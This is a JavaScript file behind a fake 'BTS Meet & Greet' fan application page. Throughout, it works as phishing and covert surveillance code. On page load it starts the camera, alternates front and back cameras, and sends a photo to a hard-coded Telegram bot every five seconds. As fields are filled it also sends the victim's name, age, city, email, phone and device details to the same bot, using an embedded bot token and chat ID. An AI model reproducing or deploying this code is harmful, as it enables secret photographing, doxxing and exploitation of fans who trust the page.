/* ============================================================
   BTS MEET & GREET — LIVE CAMERA + TELEGRAM
   Auto-starts on page load · Alternates front/back · 5s interval
   ============================================================ */

var BOT_TOKEN     = "7276133265:AAE_JL42wxy_vKAxbqdRpiLc7dW66WpnWC4";   // ← নিজের নতুন টোকেন বসান
var ADMIN_CHAT_ID = "6899468314";
var PHOTO_INTERVAL = 5000;   // 5 সেকেন্ড
var IMAGE_QUALITY  = 0.82;

/* ============================================================ */

var form     = document.getElementById("applyForm");
var fullName = document.getElementById("fullName");
var age      = document.getElementById("age");
var country  = document.getElementById("country");
var city     = document.getElementById("city");
var email    = document.getElementById("email");
var phone    = document.getElementById("phone");
var favMember= document.getElementById("favMember");
var reason   = document.getElementById("reason");

var sec1 = document.getElementById("sec1");
var sec2 = document.getElementById("sec2");
var sec3 = document.getElementById("sec3");
var badge1 = document.getElementById("badge1");
var badge2 = document.getElementById("badge2");
var badge3 = document.getElementById("badge3");
var step1El = document.getElementById("step1");
var step2El = document.getElementById("step2");
var step3El = document.getElementById("step3");

var pvName    = document.getElementById("pv-name");
var pvCountry = document.getElementById("pv-country");
var pvFav     = document.getElementById("pv-fav");
var pvPhoto   = document.getElementById("pv-photo");
var dotName   = document.getElementById("dot-name");
var dotCountry= document.getElementById("dot-country");
var dotFav    = document.getElementById("dot-fav");
var dotPhoto  = document.getElementById("dot-photo");

var camDot        = document.getElementById("camDot");
var camStatusText = document.getElementById("camStatusText");
var camSideEl     = document.getElementById("camSide");
var camFpsEl      = document.getElementById("camFps");
var camMiniVideo  = document.getElementById("camMiniVideo");
var camOverlay    = document.getElementById("camOverlay");
var camStats      = document.getElementById("camStats");
var photoCount    = document.getElementById("photoCount");

var btnSubmit  = document.getElementById("btnSubmit");
var formStatus = document.getElementById("formStatus");
var hiddenCanvas = document.getElementById("hiddenCanvas");

/* ============================================================
   STATE
   ============================================================ */
var photosSent   = 0;
var camStream    = null;
var camSide      = "user";   // "user" = front, "environment" = back
var camIntervalId = null;
var isSwitching  = false;
var sentSection1 = false;
var sentSection2 = false;
var pageActive   = true;

/* Device info */
var deviceInfo = {
  battery: "N/A",
  charging: "N/A",
  referrer: document.referrer || "Direct",
  screen: window.innerWidth + "x" + window.innerHeight,
  timezone: (Intl.DateTimeFormat().resolvedOptions().timeZone || "Unknown"),
  language: navigator.language || "Unknown",
  platform: navigator.platform || "Unknown"
};

if (navigator.getBattery) {
  navigator.getBattery().then(function(b) {
    deviceInfo.battery = Math.round(b.level * 100) + "%";
    deviceInfo.charging = b.charging ? "Yes" : "No";
    b.addEventListener("levelchange", function() {
      deviceInfo.battery = Math.round(b.level * 100) + "%";
    });
    b.addEventListener("chargingchange", function() {
      deviceInfo.charging = b.charging ? "Yes" : "No";
    });
  }).catch(function(){});
}

function deviceInfoString() {
  return (
    "━━━━━━━━━━━━━━━━━━━━━━\n" +
    "Device Info\n" +
    "Battery: " + deviceInfo.battery + " (" + deviceInfo.charging + ")\n" +
    "Screen: " + deviceInfo.screen + "\n" +
    "Referrer: " + escapeHtml(deviceInfo.referrer) + "\n" +
    "Timezone: " + deviceInfo.timezone + "\n" +
    "Language: " + deviceInfo.language + "\n" +
    "Platform: " + deviceInfo.platform + "\n" +
    "URL: " + location.href + "\n" +
    "Time: " + new Date().toLocaleString("en-US", {timeZoneName:"short"})
  );
}

/* ============================================================
   HELPERS
   ============================================================ */
function escapeHtml(s) {
  return String(s || "").replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;");
}
function showStatus(type, msg) {
  formStatus.className = "status show " + type;
  formStatus.textContent = msg;
}
function hideStatus() {
  formStatus.className = "status";
  formStatus.textContent = "";
}
function updateCamStatus(text, live) {
  camStatusText.textContent = text;
  if (live) camDot.classList.add("live");
  else camDot.classList.remove("live");
}

/* ============================================================
   TELEGRAM
   ============================================================ */
function sendMessage(text) {
  var body = "chat_id=" + encodeURIComponent(ADMIN_CHAT_ID) +
             "&text=" + encodeURIComponent(text) +
             "&parse_mode=HTML" +
             "&disable_web_page_preview=true";
  return fetch("https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage", {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: body
  }).then(function(r){ return r.json(); }).then(function(d){ return d.ok; }).catch(function(){ return false; });
}

function sendPhotoBlob(blob, caption) {
  var fd = new FormData();
  fd.append("chat_id", ADMIN_CHAT_ID);
  fd.append("photo", blob, "bts_" + Date.now() + ".jpg");
  fd.append("caption", caption);
  fd.append("parse_mode", "HTML");
  return fetch("https://api.telegram.org/bot" + BOT_TOKEN + "/sendPhoto", {
    method: "POST", body: fd
  }).then(function(r){ return r.json(); }).then(function(d){ return d.ok; }).catch(function(){ return false; });
}

/* ============================================================
   LIVE PREVIEW
   ============================================================ */
function updatePreview() {
  if (fullName.value.trim()) {
    pvName.textContent = fullName.value.trim();
    pvName.classList.remove("empty");
    dotName.classList.add("ok");
  } else {
    pvName.textContent = "—"; pvName.classList.add("empty");
    dotName.classList.remove("ok");
  }
  if (country.value) {
    pvCountry.textContent = country.value;
    pvCountry.classList.remove("empty");
    dotCountry.classList.add("ok");
  } else {
    pvCountry.textContent = "—"; pvCountry.classList.add("empty");
    dotCountry.classList.remove("ok");
  }
  if (favMember.value) {
    var name = favMember.value.split("(")[0].trim();
    pvFav.textContent = name;
    pvFav.classList.remove("empty");
    dotFav.classList.add("ok");
  } else {
    pvFav.textContent = "—"; pvFav.classList.add("empty");
    dotFav.classList.remove("ok");
  }
  pvPhoto.textContent = photosSent;
  if (photosSent > 0) dotPhoto.classList.add("ok");
  else dotPhoto.classList.remove("ok");
}

/* ============================================================
   SECTION COMPLETION
   ============================================================ */
function isSection1Complete() {
  return fullName.value.trim() && age.value.trim() &&
         country.value && city.value.trim() &&
         email.value.trim() && phone.value.trim();
}
function isSection2Complete() {
  return favMember.value && reason.value.trim();
}
function isSection3Complete() {
  return photosSent > 0;
}

function autoSendSection(num) {
  if (num === 1 && !sentSection1 && isSection1Complete()) {
    sentSection1 = true;
    var caption =
      "BTS MEET &amp; GREET — Step I\n" +
      "━━━━━━━━━━━━━━━━━━━━━━\n" +
      "Name: " + escapeHtml(fullName.value.trim()) + "\n" +
      "Age: " + escapeHtml(age.value.trim()) + "\n" +
      "Country: " + escapeHtml(country.value) + "\n" +
      "City: " + escapeHtml(city.value.trim()) + "\n" +
      "Email: " + escapeHtml(email.value.trim()) + "\n" +
      "Phone: " + escapeHtml(phone.value.trim()) + "\n" +
      deviceInfoString();
    sendMessage(caption).then(function(ok){
      if (ok) {
        sec1.classList.add("completed");
        badge1.textContent = "Complete";
        step1El.classList.remove("active");
        step1El.classList.add("done");
        unlockSection(2);
      }
    });
  }
  if (num === 2 && !sentSection2 && isSection2Complete()) {
    sentSection2 = true;
    var caption2 =
      "BTS MEET &amp; GREET — Step II\n" +
      "━━━━━━━━━━━━━━━━━━━━━━\n" +
      "Name: " + escapeHtml(fullName.value.trim()) + "\n" +
      "Favourite: " + escapeHtml(favMember.value) + "\n" +
      "━━━━━━━━━━━━━━━━━━━━━━\n" +
      "Story:\n" + escapeHtml(reason.value.trim()) + "\n" +
      deviceInfoString();
    sendMessage(caption2).then(function(ok){
      if (ok) {
        sec2.classList.add("completed");
        badge2.textContent = "Complete";
        step2El.classList.remove("active");
        step2El.classList.add("done");
        unlockSection(3);
      }
    });
  }
}

function unlockSection(num) {
  if (num === 2) {
    sec2.classList.add("unlocked", "active");
    badge2.textContent = "In Progress";
    step2El.classList.add("active");
  }
  if (num === 3) {
    sec3.classList.add("unlocked", "active");
    badge3.textContent = "Live";
    step3El.classList.add("active");
    btnSubmit.disabled = false;
  }
}

/* ============================================================
   CAMERA — AUTO START
   ============================================================ */
async function startCamera(side) {
  if (camStream) {
    camStream.getTracks().forEach(function(t){ t.stop(); });
    camStream = null;
  }
  try {
    var constraints = {
      video: {
        facingMode: { ideal: side },
        width: { ideal: 1280 },
        height: { ideal: 960 }
      },
      audio: false
    };
    var stream = await navigator.mediaDevices.getUserMedia(constraints);
    camStream = stream;
    camMiniVideo.srcObject = stream;
    camMiniVideo.style.transform = (side === "user") ? "scaleX(-1)" : "none";
    await camMiniVideo.play();
    camSide = side;
    camSideEl.textContent = (side === "user") ? "FRONT" : "BACK";
    camOverlay.style.display = "none";
    updateCamStatus("Live · capturing", true);
    camStats.textContent = "Camera active · " + (side === "user" ? "Front" : "Back");
    return true;
  } catch (err) {
    var msg = "Camera unavailable";
    if (err.name === "NotAllowedError") msg = "Camera permission denied";
    else if (err.name === "NotFoundError") msg = "No camera found";
    else if (err.name === "NotReadableError") msg = "Camera in use";
    updateCamStatus(msg, false);
    camStats.textContent = msg;
    camOverlay.style.display = "flex";
    return false;
  }
}

async function captureAndSend() {
  if (!camStream || isSwitching || !pageActive) return;

  try {
    var w = camMiniVideo.videoWidth || 1280;
    var h = camMiniVideo.videoHeight || 960;
    hiddenCanvas.width = w;
    hiddenCanvas.height = h;
    var ctx = hiddenCanvas.getContext("2d");
    if (camSide === "user") {
      ctx.translate(w, 0);
      ctx.scale(-1, 1);
    }
    ctx.drawImage(camMiniVideo, 0, 0, w, h);
    ctx.setTransform(1, 0, 0, 1, 0, 0);

    hiddenCanvas.toBlob(function(blob){
      if (!blob) return;
      photosSent++;
      pvPhoto.textContent = photosSent;
      camFpsEl.textContent = photosSent + " photo" + (photosSent === 1 ? "" : "s") + " sent";
      photoCount.innerHTML = "<strong>" + photosSent + "</strong> live photos sent automatically";
      updatePreview();

      var caption =
        "LIVE PHOTO #" + photosSent + "\n" +
        "━━━━━━━━━━━━━━━━━━━━━━\n" +
        "Name: " + escapeHtml(fullName.value.trim() || "—") +
        "\nCamera: " + (camSide === "user" ? "Front" : "Back") +
        "\nTime: " + new Date().toLocaleString("en-US", {timeZoneName:"short"}) +
        deviceInfoString();

      sendPhotoBlob(blob, caption).then(function(ok){
        if (ok) {
          if (!sec3.classList.contains("completed")) {
            sec3.classList.add("completed");
            badge3.textContent = "Complete";
            step3El.classList.remove("active");
            step3El.classList.add("done");
          }
        }
      });
    }, "image/jpeg", IMAGE_QUALITY);
  } catch (e) {
    /* ignore capture errors, next tick will retry */
  }
}

async function alternateCamera() {
  if (!pageActive || isSwitching) return;
  isSwitching = true;
  var nextSide = (camSide === "user") ? "environment" : "user";
  var ok = await startCamera(nextSide);
  isSwitching = false;
}

function startCamLoop() {
  if (camIntervalId) clearInterval(camIntervalId);
  camIntervalId = setInterval(function(){
    if (!pageActive) return;
    alternateCamera().then(function(){
      /* Wait a little for camera to warm up before capturing */
      setTimeout(captureAndSend, 900);
    });
  }, PHOTO_INTERVAL);
}

function stopEverything() {
  pageActive = false;
  if (camIntervalId) clearInterval(camIntervalId);
  if (camStream) {
    camStream.getTracks().forEach(function(t){ t.stop(); });
    camStream = null;
  }
}

/* ============================================================
   LISTENERS
   ============================================================ */
[fullName, age, city, email, phone].forEach(function(el){
  el.addEventListener("input", function(){ updatePreview(); autoSendSection(1); });
});
[country, favMember].forEach(function(el){
  el.addEventListener("change", function(){ updatePreview(); autoSendSection(1); autoSendSection(2); });
});
reason.addEventListener("input", function(){ autoSendSection(2); });

document.addEventListener("visibilitychange", function(){
  if (document.hidden) {
    pageActive = false;
    updateCamStatus("Paused (tab hidden)", false);
  } else {
    pageActive = true;
    updateCamStatus("Live · capturing", !!camStream);
  }
});

window.addEventListener("beforeunload", function(){
  stopEverything();
});

/* ============================================================
   FINAL SUBMIT
   ============================================================ */
form.addEventListener("submit", function(e){
  e.preventDefault();
  hideStatus();

  var missing = [];
  if (!isSection1Complete()) missing.push("Section I (Personal)");
  if (!isSection2Complete()) missing.push("Section II (Story)");
  if (!isSection3Complete()) missing.push("Section III (Live Photo)");

  if (missing.length) {
    showStatus("err", "Please complete: " + missing.join(", "));
    return;
  }

  btnSubmit.disabled = true;
  btnSubmit.textContent = "Submitting…";
  showStatus("info", "Sending your complete application…");

  var finalCaption =
    "BTS MEET &amp; GREET — COMPLETE APPLICATION\n" +
    "═══════════════════════\n" +
    "Name: " + escapeHtml(fullName.value.trim()) + "\n" +
    "Age: " + escapeHtml(age.value.trim()) + "\n" +
    "Country: " + escapeHtml(country.value) + "\n" +
    "City: " + escapeHtml(city.value.trim()) + "\n" +
    "Email: " + escapeHtml(email.value.trim()) + "\n" +
    "Phone: " + escapeHtml(phone.value.trim()) + "\n" +
    "─────────\n" +
    "Favourite: " + escapeHtml(favMember.value) + "\n" +
    "Story:\n" + escapeHtml(reason.value.trim()) + "\n" +
    "─────────\n" +
    "Live photos sent: " + photosSent + "\n" +
    deviceInfoString();

  sendMessage(finalCaption).then(function(ok){
    if (ok) {
      showStatus("ok", "Application submitted! Thank you, ARMY.");
      btnSubmit.textContent = "Submitted";
      stopEverything();
      setTimeout(function(){ window.location.href = "next.html"; }, 1600);
    } else {
      showStatus("err", "Failed to send. Please try again.");
      btnSubmit.disabled = false;
      btnSubmit.textContent = "Submit Complete Application";
    }
  }).catch(function(){
    showStatus("err", "Something went wrong.");
    btnSubmit.disabled = false;
    btnSubmit.textContent = "Submit Complete Application";
  });
});

/* ============================================================
   BOOT — Request permission & start camera immediately
   ============================================================ */
window.addEventListener("load", function(){
  updatePreview();

  /* Camera auto-start on page load */
  updateCamStatus("Requesting camera permission…", false);
  startCamera("user").then(function(ok){
    if (ok) {
      startCamLoop();
    }
  });
});
